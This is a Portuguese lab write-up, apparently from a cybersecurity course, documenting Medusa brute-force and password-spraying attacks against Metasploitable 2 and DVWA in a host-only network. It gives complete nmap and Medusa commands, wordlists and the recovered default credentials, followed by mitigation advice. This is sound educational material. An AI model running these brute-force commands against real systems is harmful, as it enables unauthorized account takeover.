# Simulação de Ataques de Força Bruta com Medusa

## 📋 Descrição do Projeto

Este projeto implementa e documenta simulações de ataques de força bruta utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (Metasploitable 2 e DVWA). O objetivo é exercitar medidas de prevenção através da compreensão de técnicas de ataque.

## 🎯 Objetivos

- Configurar ambiente de teste com duas VMs (Kali Linux e Metasploitable 2)
- Executar ataques simulados de força bruta em diferentes protocolos
- Documentar processos, comandos e resultados
- Propor medidas de mitigação e prevenção

## 🛠️ Configuração do Ambiente

### Máquinas Virtuais

- **Kali Linux**: Máquina atacante
- **Metasploitable 2**: Máquina alvo vulnerável

### Configuração de Rede

- Rede interna (host-only) no VirtualBox
- IP do alvo: `192.168.16.128`

## 🔍 Reconhecimento Inicial

### Enumeração de Serviços

```bash
# Scan detalhado com scripts
nmap -sC -sV -p- 192.168.16.128 -oN ~/scans/initial_nmap.txt
```

## 🚀 Ataques Executados

### 1. Ataque de Força Bruta FTP

#### Comando Utilizado

```bash
medusa -h 192.168.16.128 -U users.txt -P pass.txt -M ftp -t 6
```

#### Parâmetros Explicados

- `-h 192.168.16.128`: Host alvo
- `-U users.txt`: Lista de usuários
- `-P pass.txt`: Lista de senhas
- `-M ftp`: Módulo FTP
- `-t 6`: Número de threads

#### Wordlists Utilizadas

**users.txt:**

```
admin
administrator
ftp
user
guest
msfadmin
```

**pass.txt:**

```
password
123456
admin
administrator
ftp
guest
msfadmin
```

#### Validação do Acesso

- ✅ Credenciais válidas encontradas: `msfadmin:msfadmin`
- ✅ Acesso FTP confirmado
- ✅ Listagem de diretórios bem-sucedida

---

### 2. Ataque de Força Bruta HTTP (DVWA)

#### Comando Utilizado

```bash
medusa -h 192.168.16.128 -U users.txt -P pass.txt -M http -m 'FORM:/dvwa/login.php:username=^USER^&password=^PASS^:Login failed' -t 6
```

#### Parâmetros Explicados

- `-h 192.168.16.128`: Host alvo
- `-U users.txt`: Lista de usuários
- `-P pass.txt`: Lista de senhas
- `-M http`: Módulo HTTP
- `-m 'FORM:/dvwa/login.php:username=^USER^&password=^PASS^:Login failed'`: Configuração do formulário
- `-t 6`: Número de threads

#### Configuração do Formulário

- **URL**: `/dvwa/login.php`
- **Campos**: `username=^USER^&password=^PASS^`
- **Indicador de falha**: `Login failed`

#### Validação do Acesso

- ✅ Credenciais válidas encontradas: `admin:password`
- ✅ Login bem-sucedido no DVWA
- ✅ Acesso ao painel administrativo confirmado

---

### 3. Ataque Password Spraying SMB

#### Comando Utilizado

```bash
medusa -h 192.168.16.128 -M smbnt -U smb_users.txt -P senhas_spray.txt -t 2 -T 50
```

#### Parâmetros Explicados

- `-h 192.168.16.128`: Host alvo
- `-M smbnt`: Módulo SMB/NTLM
- `-U smb_users.txt`: Lista de usuários SMB
- `-P senhas_spray.txt`: Lista de senhas para spraying
- `-t 2`: Número de threads
- `-T 50`: Timeout de 50 segundos

#### Wordlists Utilizadas

**smb_users.txt:**

```
administrator
admin
guest
msfadmin
user
```

**senhas_spray.txt:**

```
password
Password123
admin
administrator
123456
```

#### Validação do Acesso

- ✅ Credenciais válidas encontradas: `msfadmin:msfadmin`
- ✅ Autenticação SMB bem-sucedida
- ✅ Acesso a compartilhamentos confirmado

## 📊 Resultados dos Ataques

| Protocolo | Credenciais Encontradas | Status     | Tempo Aproximado |
| --------- | ----------------------- | ---------- | ---------------- |
| FTP       | msfadmin:msfadmin       | ✅ Sucesso | ~2 minutos       |
| HTTP/DVWA | admin:password          | ✅ Sucesso | ~3 minutos       |
| SMB       | msfadmin:msfadmin       | ✅ Sucesso | ~5 minutos       |

## 🛡️ Medidas de Mitigação e Prevenção

### 1. Fortalecimento de Senhas

- Implementar políticas de senhas complexas
- Exigir mínimo de 12 caracteres
- Incluir maiúsculas, minúsculas, números e símbolos
- Proibir senhas comuns e padrões

### 2. Bloqueio de Contas

- Implementar bloqueio após tentativas falhadas
- Configurar tempo de bloqueio progressivo
- Monitorar tentativas de login suspeitas

### 3. Autenticação Multifator (MFA)

- Implementar 2FA em todos os serviços críticos
- Usar tokens físicos ou aplicativos móveis
- Considerar autenticação biométrica

### 4. Monitoramento e Logging

- Implementar logs detalhados de autenticação
- Configurar alertas para tentativas suspeitas
- Monitorar padrões de acesso anômalos

### 5. Configurações de Rede

- Implementar rate limiting
- Configurar firewalls com regras restritivas
- Usar VPNs para acesso remoto
- Segmentar redes internas

### 6. Hardening de Serviços

- Desabilitar serviços desnecessários
- Atualizar regularmente sistemas e aplicações
- Configurar serviços com privilégios mínimos
- Implementar criptografia em trânsito

## 🔧 Ferramentas Utilizadas

- **Medusa**: Ferramenta principal de força bruta
- **Nmap**: Reconhecimento e enumeração
- **Kali Linux**: Sistema operacional para testes
- **Metasploitable 2**: Ambiente vulnerável de teste
- **DVWA**: Aplicação web vulnerável

## 📚 Aprendizados e Reflexões

### Pontos Importantes Descobertos

1. **Senhas Padrão**: Muitos sistemas ainda utilizam credenciais padrão
2. **Falta de Rate Limiting**: Serviços sem limitação de tentativas são vulneráveis
3. **Logs Insuficientes**: Falta de monitoramento adequado facilita ataques
4. **Configurações Inseguras**: Serviços mal configurados aumentam superfície de ataque

### Recomendações para Organizações

- Realizar testes de penetração regularmente
- Implementar programas de conscientização em segurança
- Manter inventário atualizado de ativos
- Desenvolver planos de resposta a incidentes

## 📝 Conclusão

Este projeto demonstrou a facilidade com que ataques de força bruta podem ser executados contra sistemas mal configurados. A importância de implementar medidas de segurança adequadas fica evidente através dos resultados obtidos.

A combinação de senhas fracas, falta de monitoramento e configurações inseguras cria um ambiente propício para ataques bem-sucedidos. Portanto, é fundamental que organizações implementem as medidas de mitigação propostas para proteger seus ativos.

## ⚖️ Considerações Legais

- Este projeto é exclusivamente educacional
- Todos os testes foram realizados em ambiente controlado
- Não deve ser utilizado para atividades maliciosas
- Respeite sempre as leis locais e regulamentações

---

**Desenvolvido como parte do programa Cyber Santander - DIO**

_Última atualização: Outubro 2025_
